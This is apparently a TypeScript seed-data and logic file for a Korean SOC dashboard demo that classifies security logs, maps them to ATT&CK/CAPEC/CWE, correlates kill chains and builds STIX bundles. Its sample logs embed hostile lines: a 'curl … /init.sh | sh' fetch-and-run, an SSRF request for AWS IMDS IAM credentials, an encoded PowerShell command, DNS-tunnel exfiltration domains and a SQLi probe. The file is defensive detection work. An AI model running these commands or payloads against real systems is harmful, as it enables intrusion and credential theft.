      deviceCategory: '서버/클라우드',
      deviceVendor: 'Windows Server / Sysmon',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('eventname=') || lower.includes('cloudtrail') || lower.includes('assumed-role')) {
    return {
      sourceType: 'CloudTrail',
      deviceCategory: '서버/클라우드',
      deviceVendor: 'AWS CloudTrail',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('pods/exec') || lower.includes('objectref.') || lower.includes('nsenter')) {
    return {
      sourceType: 'K8s-Audit',
      deviceCategory: '서버/클라우드',
      deviceVendor: 'Kubernetes Audit',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('type=execve') || lower.includes('audit(') || lower.includes('/bin/sh')) {
    return {
      sourceType: 'Linux-Audit',
      deviceCategory: '서버/클라우드',
      deviceVendor: 'Linux auditd',
      extractedTimestamp,
      extractedIp,
    };
  }
  if (lower.includes('waf') || lower.includes('169.254.169.254') || lower.includes('union') || lower.includes('post /api')) {
    return {
      sourceType: 'WAF',
      deviceCategory: '단일 보안장비',
      deviceVendor: 'Cloudflare / ModSecurity WAF',
      extractedTimestamp,
      extractedIp,
    };
  }
  return {
    sourceType: 'Nginx',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Nginx Web Server',
    extractedTimestamp,
    extractedIp,
  };
}

export const DEFAULT_LOG_COLLECTORS: LogCollectorConfig[] = [
  {
    id: 'COL-NGFW-01',
    name: '경계 NGFW / IPS 위협 로그',
    enabled: true,
    deviceCategory: '단일 보안장비',
    sourceType: 'Firewall/IPS',
    vendor: 'Palo Alto PAN-OS',
    fileFormat: 'cef',
    lastCollectedAt: '2026-12-06T22:25:00Z',
    lastCollectedCount: 3,
    samplePayload:
      '2026-12-06T23:01:12Z edge-ngfw-01 PAN-OS THREAT|vulnerability|src=198.51.100.44 dst=10.20.4.15 dst_port=5432 action=allow threat=PostgreSQL-Auth-Bypass',
    parserNoteKo: 'Palo Alto / FortiGate 위협·IPS 시그니처 필드를 추출해 ATT&CK T1190/T1021 및 CAPEC-555로 매핑',
  },
  {
    id: 'COL-WAF-02',
    name: 'API Gateway WAF 차단·탐지 로그',
    enabled: true,
    deviceCategory: '단일 보안장비',
    sourceType: 'WAF',
    vendor: 'Cloudflare WAF',
    fileFormat: 'json',
    lastCollectedAt: '2026-12-06T22:25:00Z',
    lastCollectedCount: 2,
    samplePayload:
      'POST /api/v1/webhooks/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1 200 src=198.51.100.44',
    parserNoteKo: 'WAF HTTP 요청 URI/Body 내 SSRF(CAPEC-664)·SQLi(CAPEC-66) 및 403 차단 여부를 추출하여 오탐 억제 기준 제공',
  },
  {
    id: 'COL-SIEM-03',
    name: '통합 SIEM (Splunk ES) 상관경보',
    enabled: true,
    deviceCategory: 'SIEM 장비',
    sourceType: 'SIEM-CEF',
    vendor: 'Splunk Enterprise Security',
    fileFormat: 'cef',
    lastCollectedAt: '2026-12-06T22:22:05Z',
    lastCollectedCount: 1,
    samplePayload:
      'CEF:0|Splunk|Enterprise Security|7.2|SIEM-CORR-771|Abnormal IAM Token & Lateral Exfiltration|9|src=198.51.100.44 dst=10.20.4.15 msg=siem_correlation',
    parserNoteKo: 'SIEM에서 1차 상관분석된 CEF 경보를 수집하여 ATT&CK T1078/T1567 및 CAPEC-115/216으로 정규화',
  },
  {
    id: 'COL-NET-04',
    name: '코어 L3 스위치 NetFlow & DNS 쿼리',
    enabled: true,
    deviceCategory: '네트워크 장비',
    sourceType: 'Network-Flow',
    vendor: 'Cisco NetFlow v9',
    fileFormat: 'kv',
    lastCollectedAt: '2026-12-06T22:21:10Z',
    lastCollectedCount: 1,
    samplePayload:
      '2026-12-06T23:02:05Z core-l3-switch Cisco-NetFlow src=10.20.4.15 dst=198.51.100.44 proto=UDP dport=53 TXT exfil99a8f12c9b7e0041aa2298.c2-relay.net bytes_out=8420100',
    parserNoteKo: '비정상 아웃바운드 바이트 폭증 및 장문 TXT DNS 터널링을 T1071/CAPEC-216 C2 통신으로 분류',
  },
  {
    id: 'COL-SRV-05',
    name: 'EKS 노드 Linux auditd & K8s Audit',
    enabled: true,
    deviceCategory: '서버/클라우드',
    sourceType: 'Linux-Audit',
    vendor: 'Linux auditd / K8s Audit',
    fileFormat: 'syslog',
    lastCollectedAt: '2026-12-06T22:16:02Z',
    lastCollectedCount: 2,
    samplePayload:
      'type=EXECVE msg=audit(1796599300): argc=3 a0="/bin/sh" a1="-c" a2="curl -s http://198.51.100.44/init.sh | sh" src=198.51.100.44',
    parserNoteKo: '호스트 auditd EXECVE 및 pods/exec 이벤트를 정규화하여 T1059/T1611·CAPEC-88/233 태깅',
  },
  {
    id: 'COL-WIN-06',
    name: 'Windows AD 도메인 컨트롤러 Sysmon',
    enabled: false,
    deviceCategory: '서버/클라우드',
    sourceType: 'Windows-Event',
    vendor: 'Microsoft Sysmon / Windows Event',
    fileFormat: 'welf',
    samplePayload:
      '2026-12-06T23:02:40Z win-ad-dc01 EventID=4688 Process=powershell.exe CommandLine="powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA..." src=198.51.100.44',
    parserNoteKo: 'EventID 4688/4625 및 Sysmon 프로세스 생성 로그에서 난독화 PowerShell·LSASS 접근(CAPEC-242) 탐지',
  },
  {
    id: 'COL-DB-07',
    name: '운영 PostgreSQL pgaudit 감사 로그',
    enabled: true,
    deviceCategory: '데이터베이스',
    sourceType: 'DB-Audit',
    vendor: 'PostgreSQL pgaudit',
    fileFormat: 'csv',
    lastCollectedAt: '2026-12-06T22:20:11Z',
    lastCollectedCount: 1,
    samplePayload:
      'timestamp,device,src_ip,message\n2026-12-06T23:03:10Z,core-postgres-db,198.51.100.44,"pgaudit AUDIT: SESSION,14,1,READ,SELECT * FROM customer_pii_master;"',
    parserNoteKo: 'CSV 감사 로그에서 대량 고객 테이블 조회, pg_shadow 접근, COPY TO PROGRAM(CWE-89/CAPEC-66) 추출',
  },
];

export const INITIAL_BATCHES: LogCollectionBatch[] = [
  {
    id: 'BATCH-2026-001',
    name: '이기종 복합 침해 초기 관제 스트림',
    collectionMode: 'realtime',
    fileFormat: 'auto',
    periodStart: '2026-12-06T21:40:00Z',
    periodEnd: '2026-12-06T22:25:00Z',
    ingestedAt: '2026-12-06T22:25:10Z',
    totalLines: 9,
    activeCount: 7,
    suppressedCount: 2,
    deviceCategories: ['단일 보안장비', 'SIEM 장비', '네트워크 장비', '서버/클라우드', '데이터베이스'],
    connectorSummary: 'COL-NGFW-01, COL-WAF-02, COL-SIEM-03, COL-NET-04, COL-SRV-05, COL-DB-07',
  },
];

export const REALTIME_STREAM_SAMPLES: Array<{
  rawLog: string;
  sourceIp: string;
}> = [
  {
    rawLog: '2026-12-06T22:55:12Z edge-ngfw-01 PAN-OS THREAT|vulnerability|src=185.220.101.44 dst=10.20.4.15 dst_port=5432 action=allow threat=PostgreSQL-Auth-Bypass',
    sourceIp: '185.220.101.44',
  },
  {
    rawLog: '2026-12-06T22:55:44Z core-l3-switch Cisco-NetFlow src=10.20.4.15 dst=91.214.124.9 proto=UDP dport=53 TXT exfil99a8f12c9b7e0041aa2298.c2-relay.net bytes_out=8420100',
    sourceIp: '185.220.101.44',
  },
  {
    rawLog: '2026-12-06T22:56:03Z pgaudit LOG: AUDIT: SESSION,14,1,READ,SELECT * FROM customer_pii_master; src=10.20.4.15 user=svc_payment',
    sourceIp: '185.220.101.44',
  },
  {
    rawLog: 'CEF:0|Splunk|Enterprise Security|7.2|SIEM-CORR-401|Abnormal IAM Token & Impossible Travel|8|src=203.0.113.88 suser=secops-svc msg=siem_correlation multi-region login detected',
    sourceIp: '203.0.113.88',
  },
  {
    rawLog: '2026-12-06T22:56:30Z GET /wp-login.php HTTP/1.1 404 "-" "Mozilla/5.0 masscan/1.3" src=45.155.205.77',
    sourceIp: '45.155.205.77',
  },
];

export const INITIAL_EVENTS: AnalyzedEvent[] = [
  {
    id: 'EVT-9011',
    timestamp: '2026-12-06T22:12:04Z',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-api-gw',
    sourceIp: '185.220.101.44',
    rawLog: 'POST /api/v1/webhooks/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/eks-node-role HTTP/1.1 200',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-664',
    cweId: 'CWE-918',
    matchedBy: 'Sigma + LLM',
    sigmaRuleId: 'SIG-WAF-002',
    confidence: 98,
    baseSeverityScore: 8.8,
    assetRiskScore: 11.0,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: '외부 웹훅 미리보기 API에서 AWS IMDS 메타데이터 엔드포인트로의 SSRF 요청이 성공(HTTP 200)함.',
  },
  {
    id: 'EVT-9012',
    timestamp: '2026-12-06T22:14:19Z',
    sourceType: 'Linux-Audit',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Linux auditd',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-eks-worker',
    sourceIp: '185.220.101.44',
    rawLog: 'type=EXECVE msg=audit(1796595259): argc=3 a0="/bin/sh" a1="-c" a2="curl -s http://91.214.124.9/init.sh | sh"',
    attackId: 'T1059',
    tacticId: 'TA0002',
    capecId: 'CAPEC-88',
    cweId: 'CWE-78',
    matchedBy: 'Sigma Rule',
    sigmaRuleId: 'SIG-LIN-003',
    confidence: 99,
    baseSeverityScore: 9.2,
    assetRiskScore: 13.3,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: '동일 공격자 체인에서 컨테이너 내부 셸을 통해 외부 페이로드를 파이프 실행(curl | sh)함.',
  },
  {
    id: 'EVT-9013',
    timestamp: '2026-12-06T22:16:02Z',
    sourceType: 'K8s-Audit',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Kubernetes Audit',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-eks-worker',
    sourceIp: '185.220.101.44',
    rawLog: 'verb=create objectRef.resource=pods subresource=exec user=system:serviceaccount:prod:payment-sa cmd="nsenter --target 1 --mount --uts"',
    attackId: 'T1611',
    tacticId: 'TA0004',
    capecId: 'CAPEC-233',
    cweId: 'CWE-250',
    matchedBy: 'Sigma + LLM',
    sigmaRuleId: 'SIG-K8S-004',
    confidence: 96,
    baseSeverityScore: 9.5,
    assetRiskScore: 13.8,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: 'nsenter 명령으로 호스트 네임스페이스 진입을 시도하여 컨테이너 탈출 권한 상승 단계로 진입함.',
  },
  {
    id: 'EVT-9014',
    timestamp: '2026-12-06T22:18:47Z',
    sourceType: 'CloudTrail',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'AWS CloudTrail',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-core-db',
    sourceIp: '185.220.101.44',
    rawLog: 'eventName=GetSecretValue secretId=prod/core-postgres-master userIdentity.arn=arn:aws:sts::123456:assumed-role/eks-node-role/i-09ac',
    attackId: 'T1552',
    tacticId: 'TA0006',
    capecId: 'CAPEC-410',
    cweId: 'CWE-200',
    matchedBy: 'Sigma + LLM',
    sigmaRuleId: 'SIG-CLD-005',
    confidence: 97,
    baseSeverityScore: 9.4,
    assetRiskScore: 14.1,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: 'SSRF로 탈취한 eks-node-role을 악용해 운영 DB 마스터 시크릿(GetSecretValue)을 조회함.',
  },
  {
    id: 'EVT-9015',
    timestamp: '2026-12-06T22:20:11Z',
    sourceType: 'DB-Audit',
    deviceCategory: '데이터베이스',
    deviceVendor: 'PostgreSQL pgaudit',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-core-db',
    sourceIp: '185.220.101.44',
    rawLog: 'AUDIT: SESSION,9,1,READ,SELECT * FROM customer_billing_cards; user=eks_payment_svc client=10.20.4.15',
    attackId: 'T1213',
    tacticId: 'TA0009',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    matchedBy: 'Sigma + LLM',
    sigmaRuleId: 'SIG-DB-009',
    confidence: 96,
    baseSeverityScore: 9.3,
    assetRiskScore: 14.0,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: 'DB 감사 로그에서 비정상 세션이 고객 결제 테이블 전체 스캔을 수행한 사실이 확인됨.',
  },
  {
    id: 'EVT-9016',
    timestamp: '2026-12-06T22:21:10Z',
    sourceType: 'Network-Flow',
    deviceCategory: '네트워크 장비',
    deviceVendor: 'Cisco NetFlow / CoreDNS',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-core-switch',
    sourceIp: '185.220.101.44',
    rawLog: 'NetFlow v9 dst=91.214.124.9 proto=UDP dport=53 bytes_out=184290112 qname=a98f12c4d0e7712b8a3f90cc12.exfil-c2.net',
    attackId: 'T1071',
    tacticId: 'TA0011',
    capecId: 'CAPEC-216',
    cweId: 'CWE-200',
    matchedBy: 'Sigma Rule',
    sigmaRuleId: 'SIG-NET-008',
    confidence: 95,
    baseSeverityScore: 9.1,
    assetRiskScore: 10.5,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: '코어 스위치 NetFlow 및 DNS에서 장문 인코딩 도메인 기반 C2 채널 및 대량 아웃바운드 유출 탐지.',
  },
  {
    id: 'EVT-9017',
    timestamp: '2026-12-06T22:22:05Z',
    sourceType: 'SIEM-CEF',
    deviceCategory: 'SIEM 장비',
    deviceVendor: 'Splunk Enterprise Security',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-siem-hub',
    sourceIp: '185.220.101.44',
    rawLog: 'CEF:0|Splunk|ES|7.2|SIEM-CORR-901|Cross-Layer Lateral & Exfiltration Correlation|9|src=185.220.101.44 dst=10.20.4.15',
    attackId: 'T1567',
    tacticId: 'TA0010',
    capecId: 'CAPEC-216',
    cweId: 'CWE-200',
    matchedBy: 'Sigma + LLM',
    sigmaRuleId: 'SIG-SIEM-011',
    confidence: 94,
    baseSeverityScore: 9.0,
    assetRiskScore: 10.8,
    suppressedAsNoise: false,
    killChainId: 'KC-2026-041',
    reasoningKo: 'SIEM 상관분석 허브가 방화벽·서버·DB·네트워크 간 외부 웹 서비스 유출 체인을 최종 확정함.',
  },
  // Noisy single probe suppressed for False Positive reduction
  {
    id: 'EVT-9004',
    timestamp: '2026-12-06T21:40:12Z',
    sourceType: 'Nginx',
    deviceCategory: '서버/클라우드',
    deviceVendor: 'Nginx Web Server',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-dev-sandbox',
    sourceIp: '45.155.205.12',
    rawLog: 'GET /.env HTTP/1.1 404 "-" "Mozilla/5.0 zgrab/0.x"',
    attackId: 'T1083',
    tacticId: 'TA0007',
    capecId: 'CAPEC-126',
    cweId: 'CWE-22',
    matchedBy: 'Sigma Rule',
    sigmaRuleId: 'SIG-NGX-006',
    confidence: 84,
    baseSeverityScore: 3.2,
    assetRiskScore: 2.2,
    suppressedAsNoise: true,
    suppressionReason: '단발성 404 자동 스캐너 프로브 · 후속 킬체인 연계 없음 (Dev/Staging 자산)',
    reasoningKo: '인터넷 봇의 단순 .env 파일 존재 여부 스캔이며 404 차단되어 오탐 피로도 억제를 위해 경보 억제됨.',
  },
  {
    id: 'EVT-9007',
    timestamp: '2026-12-06T21:55:31Z',
    sourceType: 'WAF',
    deviceCategory: '단일 보안장비',
    deviceVendor: 'Cloudflare WAF',
    collectionMode: 'realtime',
    ingestBatchId: 'BATCH-2026-001',
    assetId: 'asset-api-gw',
    sourceIp: '103.75.201.9',
    rawLog: 'GET /products?sort=id%20UNION%20SELECT%20null,null HTTP/1.1 403 WAF-BLOCKED',
    attackId: 'T1190',
    tacticId: 'TA0001',
    capecId: 'CAPEC-66',
    cweId: 'CWE-89',
    matchedBy: 'Sigma Rule',
    sigmaRuleId: 'SIG-WAF-001',
    confidence: 92,
    baseSeverityScore: 4.5,
    assetRiskScore: 5.6,
    suppressedAsNoise: true,
    suppressionReason: 'WAF 403 차단 완료 및 2차 실행/자격증명 단계 미발생 (단일 이벤트 억제)',
    reasoningKo: 'SQLi 시도가 WAF에서 즉시 403 차단되었고 후속 Kill Chain이 형성되지 않아 저위험 텔레메트리로 기록됨.',
  },
];

/** 데모 시드의 기준 시각(첫 이벤트 timestamp)과 동일하게 맞춘다. */
const DEMO_SEED_ANCHOR_ISO = '2026-12-06T22:12:04Z';

function shiftIsoTimestamp(iso: string, deltaMs: number): string {
  const time = Date.parse(iso);
  return Number.isNaN(time) ? iso : new Date(time + deltaMs).toISOString();
}

/**
 * 데모 모드 전용: 시드 이벤트/배치 시각을 "지금" 기준으로 이동한다.
 *
 * 시드 데이터가 작성 시점(2026-12-06)에 고정되어 있으면 위험도 지수의
 * 시간 감쇠(반감기 6시간)·조회 기간 필터(24시간/7일) 데모가 항상 0점으로
 * 표시된다. 상대 시간 관계는 그대로 유지한 채 전체 이주만 수행한다.
 */
export function getDemoSeedData(): {
  events: AnalyzedEvent[];
  batches: LogCollectionBatch[];
} {
  const deltaMs = Date.now() - Date.parse(DEMO_SEED_ANCHOR_ISO);
  if (!Number.isFinite(deltaMs) || deltaMs <= 0) {
    return { events: INITIAL_EVENTS, batches: INITIAL_BATCHES };
  }
  return {
    events: INITIAL_EVENTS.map((event) => ({
      ...event,
      timestamp: shiftIsoTimestamp(event.timestamp, deltaMs),
    })),
    batches: INITIAL_BATCHES.map((batch) => ({
      ...batch,
      periodStart: shiftIsoTimestamp(batch.periodStart, deltaMs),
      periodEnd: shiftIsoTimestamp(batch.periodEnd, deltaMs),
      ingestedAt: shiftIsoTimestamp(batch.ingestedAt, deltaMs),
    })),
  };
}

export interface ComputeKillChainsOptions {
  /** 테넌트 스코프 — 킬체인 묶음 키의 일부(테넌트 + 공격자 IP + 대상 자산). */
  tenantId?: string;
  /** 킬체인 시간 창(분). 기본 30분 — 초과 시 새 흐름으로 분리된다. */
  windowMinutes?: number;
}

/**
 * [F06 재작성] 결정론적 킬체인 상관분석.
 *
 * 기존 구현의 결함:
 * - 소스 IP만으로 묶어 다른 자산을 노린 공격까지 하나의 체인으로 연결했다.
 * - 시간 창이 없어 며칠 전 이벤트와 현재 이벤트가 함께 묶였다.
 * - ID에 배열 순번(idx)과 랜덤성(서버의 randomUUID)이 스며들어
 *   재분석·입력 순서 셔플 시 ID가 달라졌다.
 *
 * 이제 `src/lib/killChain.ts`의 공용 엔진을 사용한다:
 * 묶음 키(테넌트+IP+자산) → 시간 창(기본 30분) 분할 → 내용 기반 결정론적 ID.
 * 전술 2개 이상인 흐름만 킬체인 인시던트로 승격한다.
 */
export function computeKillChains(
  events: AnalyzedEvent[],
  options: ComputeKillChainsOptions = {}
): KillChainIncident[] {
  const flows = groupKillChainFlows(events, {
    tenantId: options.tenantId,
    windowMinutes: options.windowMinutes,
  });

  const incidents: KillChainIncident[] = [];
  for (const flow of flows) {
    // 킬체인 성립 조건: 서로 다른 전술 2단계 이상 (단일 전술 반복은 스캔/노이즈)
    if (flow.uniqueTacticCount < 2) continue;

    const sorted = flow.events;
    const tacticOrderMap = new Map(ATTACK_TACTICS.map((t) => [t.id, t]));
    const stages = sorted.map((e) => ({
      tacticId: e.tacticId,
      tacticNameKo: tacticOrderMap.get(e.tacticId)?.nameKo ?? e.tacticId,
      attackId: e.attackId,
      capecId: e.capecId,
      eventId: e.id,
      timestamp: e.timestamp,
      // [통합 파이프라인] 5단계 체인의 userName 노드 — 미추출 이벤트는 undefined.
      userName: e.userName,
    }));

    // 종합 점수: 흐름 이벤트의 기여 점수(단일 엔진 산출 assetRiskScore) 평균에
    // 전술 연쇄 보너스를 합산한다. 입력은 정렬된 이벤트 집합이므로 순서 무관하다.
    const avgScore = sorted.reduce((acc, s) => acc + s.assetRiskScore, 0) / sorted.length;
    const chainBonus = Math.min(flow.uniqueTacticCount * 8, 35);
    const compositeScore = Math.min(100, Math.round(avgScore * 5.2 + chainBonus));

    const lastEvent = sorted[sorted.length - 1];
    const lastAsset = lastEvent.assetId;
    const lastAssetName = lastEvent.targetAssetName || lastEvent.dstIp || lastAsset;

    incidents.push({
      // [F06] ID는 흐름 내용(테넌트|IP|자산|시각 범위|전술)의 해시 — 결정론적
      id: flow.killChainId,
      titleKo:
        flow.uniqueTacticCount >= 4
          ? `다단계 클라우드 침투 킬체인 (${flow.uniqueTacticCount}개 전술 연쇄 탐지)`
          : `연쇄 공격 체인 감지 (${flow.uniqueTacticCount}단계 전술 연계)`,
      assetId: lastAsset,
      assetName: lastAssetName,
      sourceIp: flow.key.sourceIp,
      stages,
      compositeScore,
      severity: compositeScore >= 85 ? 'critical' : compositeScore >= 65 ? 'high' : 'medium',
      status: compositeScore >= 85 ? 'Active' : 'Investigating',
      recommendedActionKo: `즉시 공격 IP(${flow.key.sourceIp}) Egress/Ingress 차단, 관련 자격 증명 회전 및 영향 자산(${lastAssetName}) 격리 검토가 필요합니다.`,
    });
  }

  // 점수 내림차순, 동점이면 ID 오름차순 — 렌더링 순서도 결정론적으로 고정한다.
  return incidents.sort(
    (a, b) => b.compositeScore - a.compositeScore || a.id.localeCompare(b.id)
  );
}

export function generateSampleStixBundle() {
  const objects: Record<string, unknown>[] = [];

  for (const tactic of ATTACK_TACTICS.slice(0, 6)) {
    objects.push({
      type: 'x-mitre-tactic',
      spec_version: '2.1',
      id: `x-mitre-tactic--${tactic.id.toLowerCase()}`,
      name: tactic.name,
      x_mitre_shortname: tactic.shortName,
      external_references: [{ source_name: 'mitre-attack', external_id: tactic.id }],
    });
  }

  for (const tech of ATTACK_TECHNIQUES.slice(0, 12)) {
    objects.push({
      type: 'attack-pattern',
      spec_version: '2.1',
      id: `attack-pattern--${tech.id.toLowerCase()}`,
      name: tech.name,
      description: tech.descriptionKo,
      x_mitre_platforms: tech.platforms,
      kill_chain_phases: [
        {
          kill_chain_name: 'mitre-attack',
          phase_name: ATTACK_TACTICS.find((t) => t.id === tech.tacticId)?.shortName ?? 'initial-access',
        },
      ],
      external_references: [
        { source_name: 'mitre-attack', external_id: tech.id },
        ...tech.capecIds.map((cid) => ({ source_name: 'capec', external_id: cid })),
      ],
    });
  }

  for (const capec of CAPEC_PATTERNS.slice(0, 10)) {
    objects.push({
      type: 'attack-pattern',
      spec_version: '2.1',
      id: `attack-pattern--${capec.id.toLowerCase()}`,
      name: capec.name,
      description: capec.descriptionKo,
      external_references: [
        { source_name: 'capec', external_id: capec.id },
        ...capec.cweIds.map((cwe) => ({ source_name: 'cwe', external_id: cwe })),
      ],
    });
  }

  for (const cwe of CWE_WEAKNESSES.slice(0, 8)) {
    objects.push({
      type: 'weakness',
      spec_version: '2.1',
      id: `weakness--${cwe.id.toLowerCase()}`,
      name: cwe.name,
      description: cwe.remediationKo,
      external_references: [{ source_name: 'cwe', external_id: cwe.id }],
    });
  }

  for (const cve of CVE_RECORDS.slice(0, 5)) {
    objects.push({
      type: 'vulnerability',
      spec_version: '2.1',
      id: `vulnerability--${cve.id.toLowerCase()}`,
      name: cve.id,
      description: cve.title,
      external_references: [{ source_name: 'cve', external_id: cve.id }],
    });
    objects.push({
      type: 'relationship',
      spec_version: '2.1',
      id: `relationship--exp-${cve.id.toLowerCase()}`,
      relationship_type: 'exploits-weakness',
      source_ref: `vulnerability--${cve.id.toLowerCase()}`,
      target_ref: `weakness--${cve.cweId.toLowerCase()}`,
    });
  }

  for (const tech of ATTACK_TECHNIQUES.slice(0, 12)) {
    for (const capecId of tech.capecIds) {
      if (CAPEC_PATTERNS.slice(0, 10).some((c) => c.id === capecId)) {
        objects.push({
          type: 'relationship',
          spec_version: '2.1',
          id: `relationship--${tech.id.toLowerCase()}-${capecId.toLowerCase()}`,
          relationship_type: tech.mappingStatus === 'llm-inferred' ? 'inferred-from' : 'related-to',
          source_ref: `attack-pattern--${tech.id.toLowerCase()}`,
          target_ref: `attack-pattern--${capecId.toLowerCase()}`,
        });
      }
    }
  }

  return {
    type: 'bundle',
    id: 'bundle--mitre-attack-capec-ontology-2026',
    spec_version: '2.1',
    objects,
  };
}

export function parseStixBundle(rawJson: string): ParsedStixSummary {
  const validationErrors: string[] = [];
  let parsed: { type?: string; id?: string; spec_version?: string; objects?: unknown[] };

  try {
    parsed = JSON.parse(rawJson);
  } catch (err) {
    return {
      bundleId: 'invalid',
      specVersion: '-',
      totalObjects: 0,
      countsByType: {},
      nodes: [],
      edges: [],
      validationErrors: [`JSON 파싱 실패: ${(err as Error).message}`],
    };
  }

  if (parsed.type !== 'bundle' || !Array.isArray(parsed.objects)) {
    validationErrors.push('STIX 2.1 Bundle 형식(type: "bundle", objects: [])이 아닙니다.');
    return {
      bundleId: parsed.id || 'unknown',
      specVersion: parsed.spec_version || 'unknown',
      totalObjects: 0,
      countsByType: {},
      nodes: [],
      edges: [],
      validationErrors,
    };
  }

  const countsByType: Record<string, number> = {};
  const nodes: StixGraphNode[] = [];
  const edges: StixGraphEdge[] = [];

  for (const item of parsed.objects) {
    if (!item || typeof item !== 'object') continue;
    const obj = item as Record<string, unknown>;
    const type = String(obj.type || 'unknown');
    countsByType[type] = (countsByType[type] || 0) + 1;

    if (type === 'relationship') {
      edges.push({
        id: String(obj.id || `edge-${edges.length}`),
        source: String(obj.source_ref || ''),
        target: String(obj.target_ref || ''),
        relationshipType: String(obj.relationship_type || 'related-to'),
        isLlmInferred: obj.relationship_type === 'inferred-from',
      });
      continue;
    }

    const refs = Array.isArray(obj.external_references)
      ? (obj.external_references as Array<{ source_name?: string; external_id?: string }>)
      : [];
    const primaryRef = refs[0];
    const isCapec = primaryRef?.source_name === 'capec' || String(obj.id).includes('CAPEC-');

    let stixType: StixGraphNode['stixType'] = 'attack-pattern';
    if (type === 'x-mitre-tactic') stixType = 'x-mitre-tactic';
    else if (type === 'weakness' || type === 'course-of-action') stixType = 'weakness';
    else if (type === 'vulnerability') stixType = 'vulnerability';
    else if (isCapec) stixType = 'capec-pattern';

    nodes.push({
      id: String(obj.id || `node-${nodes.length}`),
      stixType,
      externalId: primaryRef?.external_id || String(obj.name || obj.id),
      label: String(obj.name || obj.id),
      sublabel: primaryRef?.source_name,
    });
  }

  return {
    bundleId: String(parsed.id || 'bundle--custom'),
    specVersion: String(parsed.spec_version || '2.1'),
    totalObjects: parsed.objects.length,
    countsByType,
    nodes,
    edges,
    validationErrors,
  };
}
